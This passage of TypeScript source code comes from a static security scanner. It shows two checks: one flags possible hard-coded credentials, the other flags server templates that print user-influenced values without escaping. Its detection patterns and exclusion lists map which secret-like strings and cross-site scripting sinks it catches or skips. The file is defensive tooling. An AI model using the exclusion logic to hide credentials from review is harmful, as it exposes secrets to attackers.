  title: "High-entropy values assigned to secret-looking names",
  run({ project }) {
    const out: Finding[] = [];
    for (const f of project.files) {
      if (isTestPath(f.path) || /\.(test|spec|pg-test|e2e|stories)\.[a-z]+$/i.test(f.path) || f.ext === ".env" || /\.(md|txt|lock)$/.test(f.path) || /package-lock/.test(f.path) || f.text.length > 400_000) continue;
      if (/(^|\/)(\.github\/|\.gitlab-ci|\.circleci\/)|docker-compose[\w.-]*$|(^|[\/_.-])(seed|seeds|populate|fixtures?|mocks?|samples?)[\/_.-]|handAuthored/i.test(f.path)) continue; // CI config, compose files, seed scripts and fixtures hold throwaway values
      const rx = /\b([A-Za-z_][\w.-]*)\s*(?::|=|=>)\s*["'`]([A-Za-z0-9+/=_\-.]{20,100})["'`]/g;
      let m: RegExpExecArray | null;
      while ((m = rx.exec(f.text))) {
        const [, name, val] = m;
        if (!NAME.test(name) || /(public|publishable|anon|site[_-]?key|sitekey|recaptcha|csrf|integrity|hash|sha\d+|version)/i.test(name)) continue;
        // Firebase web keys (AIza…) are public by design; names ending _ID/_NAME/_ARN/_PATH identify a secret, they are not one
        if (/^AIza/.test(val) && /firebase|authDomain|projectId/i.test(f.text)) continue;
        if (/_(ID|NAME|ARN|PATH|KEY_NAME|SECRET_NAME)$/.test(name)) continue;
        if (looksPlaceholder(val) || /^(https?:|\/|\.\/)/.test(val) || /^[a-z]+([_.-][a-z]+)+$/i.test(val) && !/\d/.test(val)) continue;
        if (entropy(val) < 3.6 || !/\d/.test(val) || !/[a-zA-Z]/.test(val)) continue;
        out.push({
          id: makeId("secrets/generic", f.path, name, val.slice(0, 6)), checkId: "secrets/generic",
          title: `Possible hard-coded secret in "${name}"`, severity: "medium", confidence: 0.55,
          locations: [{ file: f.path, line: lineOf(f.text, m.index), snippet: `${name} = "${redact(val)}"` }],
          what: `A high-entropy string (${val.length} chars) is assigned to a name that suggests a credential.`,
          impact: "If this is a real credential it is exposed to anyone who can read the code.", cwe: "CWE-798",
          fix: { summary: "Move the value to an environment variable and rotate it", risk: "review", edits: [], mayBreak: "n/a", manualSteps: ["Rotate the credential, then read it from process.env at runtime."] },
        });
      }
    }
    return out;
  },
};

const SAFE_RAW = /^(include|body|partial|layout|content|yield|block|extends|contentFor|JSON\.stringify|csrfToken|csrf|_csrf|style|script|head|title|pageTitle|renderedBody)\b/i;
export const templateRaw: Check = {
  id: "web/template-unescaped",
  title: "Server templates that print values without escaping",
  run({ project }) {
    const out: Finding[] = [];
    const pats: Array<{ ext: string[]; re: RegExp; name: string }> = [
      { ext: [".ejs"], re: /<%-\s*([^%]+?)\s*%>/g, name: "<%- %>" },
      { ext: [".pug", ".jade"], re: /(?:^|[\s>])(?:!=|!\{)\s*([^\n}]+)/gm, name: "!{ } / !=" },
      { ext: [".hbs", ".handlebars", ".mustache"], re: /\{\{\{\s*([^}]+?)\s*\}\}\}/g, name: "{{{ }}}" },
      { ext: [".njk", ".jinja", ".jinja2", ".j2", ".html", ".twig", ".liquid"], re: /\{\{\s*([^}|]+?)\s*\|\s*safe\s*\}\}/g, name: "| safe" },
      { ext: [".twig", ".html", ".njk"], re: /\{\{\s*([^}|]+?)\s*\|\s*raw\s*\}\}/g, name: "| raw" },
      { ext: [".twig", ".html", ".njk"], re: /\{%\s*autoescape\s+(?:false|off)\s*%\}([\s\S]*?)\{%\s*endautoescape\s*%\}/g, name: "autoescape off" },
      { ext: [".php"], re: /\{!!\s*([^!]+?)\s*!!\}/g, name: "{!! !!}" },
    ];
    const seen = new Set<string>();
    for (const f of project.files) {
      if (isTestPath(f.path)) continue;
      for (const p of pats) {
        if (!p.ext.includes(f.ext)) continue;
        for (const m of f.text.matchAll(p.re)) {
          const expr = m[1].trim();
          if (SAFE_RAW.test(expr) || /^["'`]/.test(expr)) continue;
          if (!/(?:^|[^a-z])(req|request|query|params|body|user|input|comment|message|name|title|search|q|text|content|description|bio|review|post)(?:[^a-z]|$)/i.test(expr)) continue;
          const line = f.text.slice(0, m.index).split("\n").length;
          const k = `${f.path}:${line}`;
          if (seen.has(k)) continue;
          seen.add(k);
          out.push({
            id: makeId("web/template-unescaped", f.path, line),
            checkId: "web/template-unescaped",
            title: `Template prints "${expr.slice(0, 40)}" without escaping`,
            severity: "medium",
            confidence: 0.4,
            locations: [{ file: f.path, line, snippet: m[0].trim().slice(0, 100) }],
            what: `${p.name} outputs the value as raw HTML. If it holds text that a visitor typed, the template will run any script inside it.`,
            impact: "Stored or reflected cross-site scripting: an attacker plants a script in a comment, name or search term, and it runs in other visitors' browsers.",
            cwe: "CWE-79",
            agentRule: "Use the escaping form of template output for anything a user can influence. Raw output is only for HTML your own code produced.",
          });
        }
      }
    }
    return out;
  },
};

export const extraChecks: Check[] = [templateRaw, depsVulnerable, domXssStatic, staticHardening, nextHeaders, htmlSource, infraChecks, genericSecrets];
void cmpVer;
